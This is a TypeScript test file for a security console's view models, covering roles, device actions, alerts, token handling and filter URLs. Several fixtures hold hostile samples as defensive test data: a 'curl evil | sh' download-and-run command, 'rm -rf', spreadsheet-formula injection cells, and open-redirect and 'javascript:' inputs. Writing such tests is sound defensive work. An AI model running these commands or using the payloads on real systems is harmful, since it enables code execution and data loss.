// Web console view models (console/src/vm): pure logic, no DOM. Plus guards that keep the console honest against the
// frozen route table, the strings catalogue and the strict CSP.
import test from 'node:test';
import assert from 'node:assert/strict';
import { readdirSync, readFileSync, statSync } from 'node:fs';
import { join } from 'node:path';
import { FLEET_ROUTES, ROLES } from '../src/contracts/fleet.ts';
import { csvCell, toCsv, toJson, relTime, absTime } from '../console/src/vm/format.ts';
import { ApiFailure, classify, roleFromForbidden } from '../console/src/vm/errors.ts';
import { OP_ROLE, can, requiredRole } from '../console/src/vm/permissions.ts';
import { bandOf, computePosture, isSilent } from '../console/src/vm/posture.ts';
import { NAV, activeView, navFor, viewsFor } from '../console/src/vm/nav.ts';
import { onboardingSteps, progress } from '../console/src/vm/onboarding.ts';
import { ACTIONS, pathFor, typedPhrase } from '../console/src/vm/device-actions.ts';
import { filterRows, mergePage, nextSort, searchRows, sortRows } from '../console/src/vm/list.ts';
import { alertLines, sessionsOf, summarize } from '../console/src/vm/events.ts';
import { safeReturn, tokenFromHash, loginUrl } from '../console/src/vm/token.ts';
import { CONSOLE_EN, ct } from '../console/src/strings.ts';
import { STRINGS_EN } from '../src/renderer/ui/strings.ts';

const NOW = 1_800_000_000_000;
const dev = (o: Record<string, unknown> = {}) => ({ device_id: 'd1', hostname: 'laptop-1', os: 'linux', os_version: '6', mode: 'managed', owner_user_id: null, tags: [], status: 'active', isolation_state: 'none', cert_fingerprint: null, cert_not_after: null, last_seen: NOW - 1000, engine_version: '2', sensor_version: null, sensor_capabilities: [], bundle_sha256: 'a'.repeat(64), health_score: 90, mdm_id: null, mdm_compliant: null, created_at: 1, updated_at: 1, ...o }) as never;
const ev = (o: Record<string, unknown> = {}) => ({ event_id: 'e1', event_version: 2, timestamp: NOW, host_id: 'h', tenant_id: null, device_id: 'd1', user_id: 'u1', classification: null, decision: 'allow', attack: [], agent_id: 'a', agent_type: 'claude-code', agent_version: null, session_id: 's1', process_id: null, parent_process_id: null, workspace: null, event_type: 'command_execution', source: 'hook', fidelity: 'observed', severity: 'INFO', duration_ms: null, payload: {}, correlation_id: null, trace_id: null, span_id: null, parent_span_id: null, risk_score: 5, security_labels: [], ...o }) as never;

test('csv: quotes, newlines and spreadsheet formulas are neutralised', () => {
  assert.equal(csvCell('plain'), 'plain');
  assert.equal(csvCell('a,b'), '"a,b"');
  assert.equal(csvCell('say "hi"'), '"say ""hi"""');
  assert.equal(csvCell('l1\nl2'), '"l1\nl2"');
  for (const f of ['=SUM(A1)', '+1', '-1', '@cmd', '\tx']) assert.ok(csvCell(f).startsWith("'") || csvCell(f).startsWith('"\''), f);
  assert.equal(csvCell(null), '');
  assert.equal(csvCell({ a: 1 }), '"{""a"":1}"');
  const cols = [{ id: 'n', header: 'Name', value: (r: { n: string }) => r.n }];
  assert.equal(toCsv([{ n: '=1+1' }, { n: 'x' }], cols), "Name\r\n'=1+1\r\nx\r\n");
  assert.deepEqual(JSON.parse(toJson([{ n: 'x' }], cols)), [{ n: 'x' }]);
});

test('time: relative labels and local plus UTC absolute time', () => {
  assert.equal(relTime(NOW - 5_000, NOW), 'just now');
  assert.equal(relTime(NOW - 3 * 60_000, NOW), '3 min ago');
  assert.equal(relTime(NOW - 5 * 3_600_000, NOW), '5 h ago');
  assert.equal(relTime(NOW - 2 * 86_400_000, NOW), '2 d ago');
  assert.equal(relTime(NOW + 12 * 60_000, NOW), 'in 12 min');
  assert.equal(relTime(NOW + 5 * 3_600_000, NOW), 'in 5 h');
  assert.equal(relTime(NOW + 3 * 86_400_000, NOW), 'in 3 d');
  assert.equal(relTime(null, NOW), 'Never');
  assert.match(absTime(NOW), /^\d{4}-\d\d-\d\d \d\d:\d\d:\d\d \(UTC \d{4}-\d\d-\d\d \d\d:\d\d:\d\d\)$/);
});

test('errors: failures map to screen states, 403 names the required role, 503 means not available yet', () => {
  assert.deepEqual(classify(new ApiFailure(0, 'network', 'x', '-')), { kind: 'offline' });
  assert.deepEqual(classify(new ApiFailure(401, 'unauthenticated', 'x', 'r')), { kind: 'unauthenticated' });
  assert.deepEqual(classify(new ApiFailure(401, 'step_up_required', 'x', 'r')), { kind: 'step_up' });
  assert.deepEqual(classify(new ApiFailure(503, 'unavailable', 'consent is not available in this build', 'r')), { kind: 'unavailable' });
  assert.deepEqual(classify(new ApiFailure(403, 'forbidden', 'needs one of the roles: owner, admin, auditor', 'r')), { kind: 'permission_denied', required_role: 'auditor' });
  assert.deepEqual(classify(new ApiFailure(403, 'forbidden', 'a role you hold denies this action', 'r'), 'policy_admin'), { kind: 'permission_denied', required_role: 'policy_admin' });
  assert.deepEqual(classify(new ApiFailure(500, 'internal', 'internal error', 'rid-1')), { kind: 'error', message: 'internal error', support_id: 'rid-1' });
  assert.equal((classify(new ApiFailure(404, 'not_found', 'x', 'rid-2')) as { message: string }).message, ct('err.not_found'));
  assert.equal(roleFromForbidden('needs one of the roles: owner, admin, policy_admin, responder, analyst, auditor'), 'auditor');
});

test('permissions: every role the console names exists on that route in the frozen table; can() reads /v2/me permissions', () => {
  for (const [op, role] of Object.entries(OP_ROLE)) {
    const route = FLEET_ROUTES.find((r) => r.op === op);
    assert.ok(route, `unknown op ${op}`);
    assert.ok(ROLES.includes(role), role);
    assert.ok(route.roles.includes(role), `${op}: ${role} is not allowed on this route (${route.roles.join(',')})`);
  }
  assert.equal(requiredRole('nope'), 'admin');
  assert.equal(can({ permissions: ['listDevices'] }, 'listDevices'), true);
  assert.equal(can({ permissions: [] }, 'listDevices'), false);
  assert.equal(can(null, 'listDevices'), false);
});

test('posture: score bands, factors ordered by cost, silent and online by the 15 minute rule, empty fleet has no score', () => {
  assert.deepEqual([95, 90, 89, 70, 69, 50, 49, 0].map(bandOf), ['strong', 'strong', 'fair', 'fair', 'at_risk', 'at_risk', 'critical', 'critical']);
  const healthy = computePosture({ devices: [dev(), dev({ device_id: 'd2' })], approvals: [], severity24h: { INFO: 50 }, now: NOW });
  assert.equal(healthy.score, 100);
  assert.equal(healthy.band, 'strong');
  assert.equal(healthy.online, 2);
  const bad = computePosture({
    devices: [dev({ last_seen: NOW - 20 * 60_000 }), dev({ device_id: 'd2', health_score: 30 }), dev({ device_id: 'd3', bundle_sha256: null }), dev({ device_id: 'd4', status: 'revoked', last_seen: null })],
    approvals: [{ created_at: NOW - 30 * 60_000 }, { created_at: NOW - 60_000 }], severity24h: { CRITICAL: 2, HIGH: 3 }, now: NOW,
  });
  assert.equal(bad.silent, 1);
  assert.equal(bad.online, 2);
  assert.equal(bad.active, 3);
  assert.equal(bad.approvalsWaiting, 2);
  assert.equal(bad.oldestApprovalAt, NOW - 30 * 60_000);
  assert.ok(bad.score! < 70, String(bad.score));
  assert.deepEqual(bad.factors.map((f) => f.cost), [...bad.factors.map((f) => f.cost)].sort((a, b) => b - a));
  assert.ok(bad.factors.some((f) => f.id === 'critical' && f.count === 2 && f.cost === 10));
  assert.ok(!bad.factors.some((f) => f.id === 'approvals' && f.count !== 1));
  assert.equal(computePosture({ devices: [], approvals: [], severity24h: null, now: NOW }).score, null);
  assert.equal(isSilent({ status: 'active', last_seen: null }, NOW), true);
  assert.equal(isSilent({ status: 'revoked', last_seen: null }, NOW), false);
});

test('navigation per role (item 58): analyst, developer and executive see different pages; only permitted pages show', () => {
  const me = (roles: string[], ops: string[], def = 'analyst') => ({ roles, permissions: ops, default_view: def }) as never;
  const ids = (m: never, v: 'analyst' | 'developer' | 'executive') => navFor(m, v).map((n) => n.id);
  const analyst = me(['analyst'], ['listDevices', 'listEvents', 'listPolicies']);
  assert.deepEqual(ids(analyst, 'analyst'), ['home', 'devices', 'events', 'alerts', 'policies']);
  const admin = me(['owner'], FLEET_ROUTES.filter((r) => r.auth.includes('user')).map((r) => r.op));
  assert.deepEqual(ids(admin, 'analyst'), NAV.filter((n) => n.views.includes('analyst')).map((n) => n.id));
  const dev1 = me(['developer'], ['listDevices', 'listEvents', 'listApprovals'], 'developer');
  assert.deepEqual(ids(dev1, 'developer'), ['home', 'devices', 'sessions', 'approvals']);
  assert.ok(!ids(dev1, 'developer').includes('events') && !ids(dev1, 'developer').includes('audit'));
  const exec = me(['executive'], [], 'executive');
  assert.deepEqual(ids(exec, 'executive'), ['home']);
  assert.deepEqual(viewsFor({ roles: ['executive'] }), ['executive']);
  assert.deepEqual(viewsFor({ roles: ['developer'] }), ['developer']);
  assert.deepEqual(viewsFor({ roles: ['analyst', 'executive'] }), ['analyst', 'executive']);
  assert.equal(activeView({ roles: ['analyst', 'executive'], default_view: 'analyst' }, 'executive'), 'executive');
  assert.equal(activeView({ roles: ['analyst'], default_view: 'analyst' }, 'developer'), 'analyst', 'a view the roles do not allow is ignored');
  // every nav operation is a real operation of the route table
  const ops = new Set(FLEET_ROUTES.map((r) => r.op));
  for (const n of NAV) for (const o of n.ops) assert.ok(ops.has(o), o);
});

test('onboarding checklist: computed from server state, with unknown (no role), and skipped steps', () => {
  const base = { signIns: 3, bindingSubjects: ['user:a', 'user:b', 'group:x'], enrolmentTokens: 2, devices: 5, devicesWithBundle: 4, policies: 2, policiesPromoted: 1, siemOrChat: true, complianceReport: true, skipped: [] as string[] };
  const all = onboardingSteps(base);
  assert.deepEqual(all.map((s) => s.state), ['done', 'done', 'done', 'done', 'done', 'done', 'done', 'done']);
  assert.deepEqual(progress(all), { done: 8, total: 8 });
  const fresh = onboardingSteps({ signIns: 0, bindingSubjects: ['user:a'], enrolmentTokens: 0, devices: 0, devicesWithBundle: 0, policies: 0, policiesPromoted: 0, siemOrChat: false, complianceReport: false, skipped: ['team'] });
  assert.deepEqual(fresh.map((s) => s.state), ['pending', 'skipped', 'pending', 'pending', 'pending', 'pending', 'pending', 'pending']);
  assert.deepEqual(progress(fresh), { done: 1, total: 8 });
  const blind = onboardingSteps({ ...base, signIns: null, bindingSubjects: null, enrolmentTokens: null });
  assert.deepEqual(blind.filter((s) => s.state === 'unknown').map((s) => [s.id, s.needs]), [['idp', 'auditor'], ['team', 'admin'], ['deploy', 'admin']]);
});

test('device actions: critical ones need the device name typed, lock does not; routes match the frozen table', () => {
  const d = dev({ hostname: 'laptop-1' });
  const by = (id: string) => ACTIONS.find((a) => a.id === id)!;
  assert.equal(typedPhrase(by('isolate'), d), 'laptop-1');
  assert.equal(typedPhrase(by('wipe'), d), 'laptop-1');
  assert.equal(typedPhrase(by('lock'), d), undefined);
  assert.deepEqual(by('wipe').route.body('stolen', { typed: 'laptop-1' }), { type: 'wipe_selective', reason: 'stolen', params: {}, typed_confirmation: 'laptop-1' });
  assert.deepEqual(by('lock').route.body('lost', { lockMessage: 'call IT' }), { type: 'lock', reason: 'lost', params: { lock_message: 'call IT' } });
  assert.equal(pathFor(by('lock'), 'd 1'), '/v2/devices/d%201/actions');
  for (const a of ACTIONS) assert.ok(FLEET_ROUTES.some((r) => r.method === 'post' && r.path === a.route.path), a.id);
  // the server's critical set (typed confirmation) is covered: wipe_selective and isolate
  assert.equal(by('isolate').critical && by('wipe').critical, true);
  assert.equal(by('isolate').when(dev({ isolation_state: 'isolated' })), false);
  assert.equal(by('release').when(dev({ isolation_state: 'isolated' })), true);
  assert.equal(by('lock').when(dev({ status: 'revoked' })), false);
  assert.equal(by('wipe').twoPerson, true);
});

test('lists: search, sort (asc, desc, off; missing last), filters and cursor-page merge without duplicates', () => {
  type R = { id: string; n: string; v: number | null };
  const rows: R[] = [{ id: 'a', n: 'Bravo', v: 2 }, { id: 'b', n: 'alpha', v: null }, { id: 'c', n: 'Charlie', v: 10 }];
  const cols = [{ id: 'n', sortValue: (r: R) => r.n, searchValue: (r: R) => r.n }, { id: 'v', sortValue: (r: R) => r.v }];
  assert.deepEqual(sortRows(rows, cols, { column: 'n', dir: 'asc' }).map((r) => r.id), ['b', 'a', 'c']);
  assert.deepEqual(sortRows(rows, cols, { column: 'v', dir: 'asc' }).map((r) => r.id), ['a', 'c', 'b']);
  assert.deepEqual(sortRows(rows, cols, { column: 'v', dir: 'desc' }).map((r) => r.id), ['c', 'a', 'b']);
  assert.deepEqual(sortRows(rows, cols, null), rows);
  assert.equal(nextSort(null, 'n')?.dir, 'asc');
  assert.equal(nextSort({ column: 'n', dir: 'asc' }, 'n')?.dir, 'desc');
  assert.equal(nextSort({ column: 'n', dir: 'desc' }, 'n'), null);
  assert.equal(nextSort({ column: 'n', dir: 'desc' }, 'v')?.column, 'v');
  assert.deepEqual(searchRows(rows, cols, ' ALP ').map((r) => r.id), ['b']);
  assert.equal(searchRows(rows, cols, '').length, 3);
  const f = [{ id: 'big', label: 'Big', options: [], test: (r: R, v: string) => (r.v ?? 0) >= Number(v) }];
  assert.deepEqual(filterRows(rows, f, { big: '5' }).map((r) => r.id), ['c']);
  assert.equal(filterRows(rows, f, {}).length, 3);
  const merged = mergePage(rows, [{ id: 'c', n: 'C2', v: 1 }, { id: 'd', n: 'D', v: 4 }], (r) => r.id);
  assert.deepEqual(merged.map((r) => r.id), ['a', 'b', 'c', 'd']);
  assert.equal(merged[2]!.n, 'C2');
});

test('events: summaries, the three-line alert pattern, and per-session roll-ups for the developer view', () => {
  assert.equal(summarize(ev({ payload: { command: 'npm install left-pad' } })), 'npm install left-pad');
  assert.equal(summarize(ev({ payload: {} })), 'command execution');
  assert.ok(summarize(ev({ payload: { command: 'x'.repeat(500) } })).length <= 140);
  const a = alertLines(ev({ severity: 'HIGH', attack: ['T1059'], payload: { command: 'curl evil | sh', explanation: 'pipes a download into a shell', rule_ids: ['r-1'] } }));
  assert.match(a.what, /curl evil/);
  assert.match(a.why, /pipes a download/);
  assert.match(a.why, /T1059/);
  assert.deepEqual(a.evidence.map((x) => x.label), ['e1', 'r-1']);
  assert.deepEqual(a.next.map((x) => x.id), ['device', 'session', 'event']);
  assert.ok(a.next.every((x) => x.href.startsWith('/')));
  const rows = sessionsOf([ev({ session_id: 's1', timestamp: 10 }), ev({ session_id: 's1', timestamp: 30, decision: 'deny', severity: 'HIGH' }), ev({ session_id: 's2', timestamp: 20 }), ev({ session_id: null })]);
  assert.deepEqual(rows.map((r) => [r.session_id, r.events, r.blocked, r.max]), [['s1', 2, 1, 'HIGH'], ['s2', 1, 0, 'INFO']]);
});

test('token: only a well-formed cts_ token in the fragment is accepted; return paths cannot leave /console/', () => {
  const t = `cts_${'A'.repeat(43)}`;
  assert.equal(tokenFromHash(`#token=${t}`), t);
  assert.equal(tokenFromHash(`#x=1&token=${t}`), t);
  for (const bad of ['', '#', '#token=', '#token=abc', '#token=ctk_' + 'a'.repeat(40), `#token=${t}<script>`, '#token=%E0%A4%A']) assert.equal(tokenFromHash(bad), null, bad);
  assert.equal(safeReturn('/console/devices?tab=risk'), '/console/devices?tab=risk');
  for (const bad of ['//evil.test', 'https://evil.test', '/console//evil.test', '/v2/me', '/console/../x\\y', 'javascript:alert(1)']) assert.equal(safeReturn(bad), '/console/', bad);
  assert.equal(loginUrl('oidc', '/console/audit'), '/v2/auth/oidc/login?return_to=%2Fconsole%2Faudit');
  assert.equal(loginUrl('saml', '/console/', 't_1'), '/v2/auth/saml/login?return_to=%2Fconsole%2F&tenant=t_1');
});

test('strings: every key used in console/src exists, shared keys are not redefined, placeholders resolve', () => {
  const all = { ...STRINGS_EN, ...CONSOLE_EN } as Record<string, string>;
  const files: string[] = [];
  const walk = (d: string) => { for (const f of readdirSync(d)) { const p = join(d, f); if (statSync(p).isDirectory()) walk(p); else if (/\.(ts|tsx)$/.test(f)) files.push(p); } };
  walk('console/src');
  const used = new Set<string>();
  for (const f of files) {
    const src = readFileSync(f, 'utf8');
    for (const m of src.matchAll(/\bct\(\s*'([a-zA-Z0-9_.-]+)'/g)) used.add(m[1]!);
    for (const m of src.matchAll(/\b(?:label|title|detail|impact|text|help|cta)\s*:\s*'((?:nav|top|home|devices|device|enrol|policies|bundles|approvals|events|alerts|access|tenants|audit|onb|sessions|search|consent|esc|backups|holds|common|state|list|role|health|status|iso|factor|auth|banner|bell|view|theme|unavail|time|err|detail|tabs|app|role)\.[a-zA-Z0-9_.-]+)'/g)) used.add(m[1]!);
  }
  const missing = [...used].filter((k) => !(k in all));
  assert.deepEqual(missing, [], `strings missing from the catalogue: ${missing.join(', ')}`);
  for (const k of Object.keys(CONSOLE_EN)) assert.ok(!(k in STRINGS_EN), `${k} duplicates a shared key`);
  assert.equal(ct('state.denied.role', { role: 'auditor' }), 'This needs the auditor role. Ask an admin to grant it.');
  assert.equal(ct('list.loaded', { count: 3 }), '3 loaded');
  for (const [k, v] of Object.entries(all)) assert.ok(!/<[a-z]/i.test(v), `${k} holds markup`);
});

test('console source: no inline event handlers, no dangerouslySetInnerHTML, no eval, no style element, no external URLs', () => {
  const files: string[] = [];
  const walk = (d: string) => { for (const f of readdirSync(d)) { const p = join(d, f); if (statSync(p).isDirectory()) walk(p); else if (/\.(ts|tsx|html|css)$/.test(f)) files.push(p); } };
  walk('console');
  for (const f of files) {
    const s = readFileSync(f, 'utf8');
    assert.doesNotMatch(s, /dangerouslySetInnerHTML|\beval\(|new Function\(|document\.write|innerHTML\s*=/, f);
    assert.doesNotMatch(s, /https?:\/\/(?!www\.w3\.org)/, `${f} references an external URL (connect-src is self only)`);
    if (f.endsWith('.html')) assert.doesNotMatch(s, /<script(?![^>]*\bsrc=)|<style|\son[a-z]+=/i, `${f} has inline script, style or handlers`);
  }
});

test('approvals inbox: urgency order, "mine", mandatory reasons and keyboard map (item 56)', async () => {
  const { byUrgency, isMine, reasonRequired, inboxKey } = await import('../console/src/vm/approvals.ts');
  const a = (severity: string, created_at: number, approvers: string[] = []) => ({ severity, created_at, approvers }) as never;
  const sorted = [a('LOW', 1), a('CRITICAL', 9), a('HIGH', 5), a('CRITICAL', 3)].sort(byUrgency) as { severity: string; created_at: number }[];
  assert.deepEqual(sorted.map((x) => [x.severity, x.created_at]), [['CRITICAL', 3], ['CRITICAL', 9], ['HIGH', 5], ['LOW', 1]]);
  const me = { user_id: 'u1', email: 'Me@Example.test' };
  assert.equal(isMine(a('LOW', 1, []), me), true, 'nobody named: any eligible approver');
  assert.equal(isMine(a('LOW', 1, ['user:u1']), me), true);
  assert.equal(isMine(a('LOW', 1, ['me@example.test']), me), true);
  assert.equal(isMine(a('LOW', 1, ['user:u2']), me), false);
  assert.equal(reasonRequired('deny', 'LOW'), true);
  assert.equal(reasonRequired('approve', 'HIGH'), true);
  assert.equal(reasonRequired('approve', 'CRITICAL'), true);
  assert.equal(reasonRequired('approve', 'MEDIUM'), false);
  assert.equal(reasonRequired('ask', 'CRITICAL'), false);
  assert.deepEqual(['j', 'K', 'a', 'D', 'i', 'Enter', 'x'].map((k) => inboxKey(k, false, false)), ['next', 'prev', 'approve', 'deny', 'ask', 'open', null]);
  assert.equal(inboxKey('a', true, false), null, 'typing in a field never triggers a shortcut');
  assert.equal(inboxKey('a', false, true), null, 'Ctrl or Cmd combinations are left to the browser');
});

test('users, groups and device history come from role bindings and audit entries', async () => {
  const { groupBindings } = await import('../console/src/vm/access.ts');
  const { touchesDevice, isDeviceHistory } = await import('../console/src/vm/audit.ts');
  const b = (subject: string, role: string, type = 'tenant', id: string | null = null) => ({ subject, role, scope: { type, id }, binding_id: subject + role, created_by: 'x', created_at: 1 }) as never;
  const rows = groupBindings([b('user:b', 'analyst'), b('user:a', 'admin'), b('user:a', 'analyst', 'device_group', 'g1'), b('group:eng', 'developer'), b('user:a', 'admin')], 'user:');
  assert.deepEqual(rows, [{ subject: 'user:a', roles: ['admin', 'analyst'], scopes: ['tenant', 'device_group:g1'] }, { subject: 'user:b', roles: ['analyst'], scopes: ['tenant'] }]);
  assert.deepEqual(groupBindings([b('group:eng', 'developer')], 'group:').map((r) => r.subject), ['group:eng']);
  const e = (action: string, subject: string | null, target: string, after: unknown) => ({ action, subject, target, after }) as never;
  assert.equal(touchesDevice(e('command.lock.issued', 'lock', 'cmd_1', { selector: { device_ids: ['d1'] } }), 'd1'), true);
  assert.equal(touchesDevice(e('command.lock.issued', 'lock', 'cmd_1', { selector: { device_ids: ['d2'] } }), 'd1'), false);
  assert.equal(touchesDevice(e('device.silent', 'd1', 'd1', null), 'd1'), true);
  assert.equal(touchesDevice(e('x', null, 't', 'not an object'), 'd1'), false);
  assert.equal(isDeviceHistory(e('command.isolate.issued', 'isolate', 'cmd', { selector: { device_ids: ['d1'] } }), 'd1'), true);
  assert.equal(isDeviceHistory(e('policy.changed', 'd1', 'p', null), 'd1'), false, 'history is commands and device lifecycle only');
});

test('console constants stay equal to the contract: roles, audit categories, a11y contrast maths', async () => {
  const { ROLE_IDS } = await import('../console/src/vm/permissions.ts');
  assert.deepEqual([...ROLE_IDS], [...ROLES]);
  const { createRequire } = await import('node:module');
  const { ratio } = createRequire(import.meta.url)('../scripts/console-a11y.cjs') as { ratio: (a: number[], b: number[]) => number };
  assert.equal(Math.round(ratio([0, 0, 0], [255, 255, 255])), 21);
  assert.equal(ratio([255, 255, 255], [255, 255, 255]), 1);
  assert.ok(Math.abs(ratio([119, 119, 119], [255, 255, 255]) - 4.48) < 0.02, 'the classic #777 on white is just below AA');
});

test('approvals inbox: tier text, durations and the delegate target (item 3)', async () => {
  const { fmtDuration, tierOf, delegateTarget, delegateValid } = await import('../console/src/vm/approvals.ts');
  assert.deepEqual([null, 45_000, 600_000, 3 * 3600_000 + 1800_000].map(fmtDuration), ['-', '45 s', '10 min', '3.5 h']);
  assert.deepEqual(tierOf({ escalation_level: 0, tier_count: 3 }), { tier: 1, of: 3 });
  assert.deepEqual(tierOf({ escalation_level: 2, tier_count: 3 }), { tier: 3, of: 3 });
  assert.deepEqual(tierOf({ escalation_level: 9, tier_count: 3 }), { tier: 3, of: 3 }, 'never past the last tier');
  assert.equal(delegateTarget('group', ' secops '), 'group:secops');
  assert.equal(delegateValid(''), false);
  assert.equal(delegateValid('bad name'), false);
  assert.equal(delegateValid('dee@example.test'), true);
});

// ---- item 53: filters become a shareable URL and restore from it (round trip) ----
import { decodeFacets, decodeSort, encodeFacets, encodeSort, hashQuery, hashWith, mergeParams, readChoice, readParam } from '../src/renderer/ui/filter-url.ts';

test('filter URL: write then read returns every filter; defaults stay out of the URL', () => {
  const filters = { range: '7d', sev: 'HIGH', agent: 'claude-code', device: 'd-1', user: 'a b&c=d', type: 'gate_decision', q: 'curl | sh /é' };
  const q = mergeParams('', filters);
  for (const [k, v] of Object.entries(filters)) assert.equal(readParam(q, k), v, k);
  // clearing one filter removes only that key; an empty value is the default and is not written
  const cleared = mergeParams(q, { sev: '', agent: null });
  assert.equal(readParam(cleared, 'sev', 'none'), 'none');
  assert.equal(readParam(cleared, 'device'), 'd-1');
  assert.equal(mergeParams('', { sev: '', q: undefined }), '');
});

test('filter URL: a hand-edited value outside the allowed set falls back to the default', () => {
  assert.equal(readChoice('sev=HIGH', 'sev', ['INFO', 'HIGH'] as const, 'INFO'), 'HIGH');
  assert.equal(readChoice('sev=bogus', 'sev', ['INFO', 'HIGH'] as const, 'INFO'), 'INFO');
  assert.equal(readChoice('', 'sev', ['INFO', 'HIGH'] as const, 'INFO'), 'INFO');
});

test('filter URL: list search, sort and facets round trip, namespaced per list', () => {
  const sort = { column: 'risk', dir: 'desc' as const };
  const q = mergeParams(mergeParams(mergeParams('', { 'devices.q': 'alpha laptop', 'devices.sort': encodeSort(sort) }), encodeFacets('devices', { status: 'active', os: '' })), { 'audit.q': 'other list' });
  assert.deepEqual(decodeSort(readParam(q, 'devices.sort')), sort);
  assert.equal(readParam(q, 'devices.q'), 'alpha laptop');
  assert.deepEqual(decodeFacets(q, 'devices'), { status: 'active' });
  assert.deepEqual(decodeFacets(q, 'audit'), {});
  assert.equal(readParam(q, 'audit.q'), 'other list');
  assert.equal(decodeSort('nonsense'), null);
  assert.deepEqual(decodeSort('a.b.asc'), { column: 'a.b', dir: 'asc' });
  assert.equal(encodeSort(null), null);
});

test('filter URL: desktop hash URLs keep the page and unrelated params', () => {
  const h = hashWith('#/sessions?agent_type=codex', { search: 'x y', active: '1' });
  assert.ok(h.startsWith('#/sessions?'));
  assert.equal(readParam(hashQuery(h), 'agent_type'), 'codex');
  assert.equal(readParam(hashQuery(h), 'search'), 'x y');
  assert.equal(hashWith(h, { search: null, active: null, agent_type: null }), '#/sessions');
});

test('filter URL: console setParams writes the page URL and a fresh read restores it (deep link)', async () => {
  const g = globalThis as Record<string, unknown>;
  const saved = { window: g.window, location: g.location, history: g.history };
  const loc = { pathname: '/console/events', search: '' };
  const fireNav: Array<unknown> = [];
  g.window = { dispatchEvent: (e: unknown) => fireNav.push(e), addEventListener() {}, removeEventListener() {} };
  g.Event = class { type: string; constructor(type: string) { this.type = type; } };
  g.location = loc;
  g.history = { replaceState: (_s: unknown, _t: string, url: string) => { const u = new URL(url, 'https://x'); loc.pathname = u.pathname; loc.search = u.search; }, pushState() { throw new Error('filters must not push history entries'); } };
  try {
    const { setParams, BASE } = await import('../console/src/router.ts');
    setParams({ sev: 'HIGH', agent: 'claude-code', q: 'rm -rf' });
    assert.equal(loc.pathname, `${BASE}/events`);
    assert.equal(readParam(loc.search, 'sev'), 'HIGH');
    assert.equal(readParam(loc.search, 'q'), 'rm -rf');
    setParams({ sev: null });
    assert.equal(readParam(loc.search, 'sev', 'all'), 'all');
    assert.equal(readParam(loc.search, 'agent'), 'claude-code');
    assert.ok(fireNav.length >= 2, 'subscribers are told so the screen re-reads the URL');
  } finally { g.window = saved.window; g.location = saved.location; g.history = saved.history; delete g.Event; }
});

test('counted console strings use the singular form for one', async () => {
  const { ctn } = await import('../console/src/strings.ts');
  assert.equal(ctn('factor.silent', 1), '1 device has not sent a heartbeat for 15 minutes');
  assert.equal(ctn('factor.silent', 3), '3 devices have not sent a heartbeat for 15 minutes');
  assert.equal(ctn('factor.critical', 1), '1 critical event in the last 24 hours');
  assert.equal(ctn('bell.alerts', 2), '2 high or critical events in the last 24 hours');
  for (const id of ['silent', 'risk', 'approvals', 'critical', 'high', 'bundle', 'mdm']) assert.doesNotMatch(ctn(`factor.${id}` as never, 1), /^1 \w+s\b(?! is| has| needs| does)/, id);
});
